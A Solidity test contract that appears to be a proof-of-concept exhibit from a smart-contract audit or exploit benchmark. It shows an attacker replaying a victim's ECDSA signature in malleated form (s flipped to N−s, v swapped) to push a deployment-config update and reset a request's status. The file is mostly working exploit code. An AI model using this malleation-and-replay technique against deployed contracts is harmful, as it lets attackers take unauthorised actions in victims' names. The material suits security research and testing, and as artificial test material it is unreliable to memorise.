// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L06_r2 is ExhibitHarness {
    uint256 constant ALICE_PK = 0xA11CE;
    uint256 constant SECP256K1_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
    uint256 constant HALF_N = 0x7FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF5D576E7357A4501DDFE92F46681B20A0;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(ALICE_PK);
        address bob = address(0xB0B);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        bytes32 pid = keccak256("malleability-project");
        string memory proposal = "proposal";
        string memory serverURL = "https://server";

        vm.prank(alice);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, proposal, dummyAddress, serverURL, address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, requestID, "proof");

        string memory updatedConfig = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        bytes memory malleatedSig = _malleate(v, r, s);

        bytes memory data = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfigWithSig.selector,
            address(mockToken),
            pid,
            requestID,
            updatedConfig,
            malleatedSig
        );

        vm.prank(bob);
        bool ok = _bypass("malleatedUpdateAccepted", address(blueprint), data);
        assertTrue(ok, "malleated signature rejected");

        uint8 st = _deploymentStatus(requestID);
        assertEq(st, 2, "status not reset to Pickup");
    }

    function _deploymentStatus(bytes32 requestID) internal view returns (uint8) {
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status query failed");
        (uint8 st, ) = abi.decode(ret, (uint8, address));
        return st;
    }

    function _malleate(uint8 v, bytes32 r, bytes32 s) internal pure returns (bytes memory) {
        if (v < 27) v += 27;
        uint256 sVal = uint256(s);
        if (sVal > HALF_N) {
            sVal = SECP256K1_N - sVal;
            v = v == 27 ? 28 : 27;
        }
        uint256 sMalleated = SECP256K1_N - sVal;
        uint8 vMalleated = v == 27 ? 28 : 27;
        return abi.encodePacked(r, bytes32(sMalleated), vMalleated);
    }
}

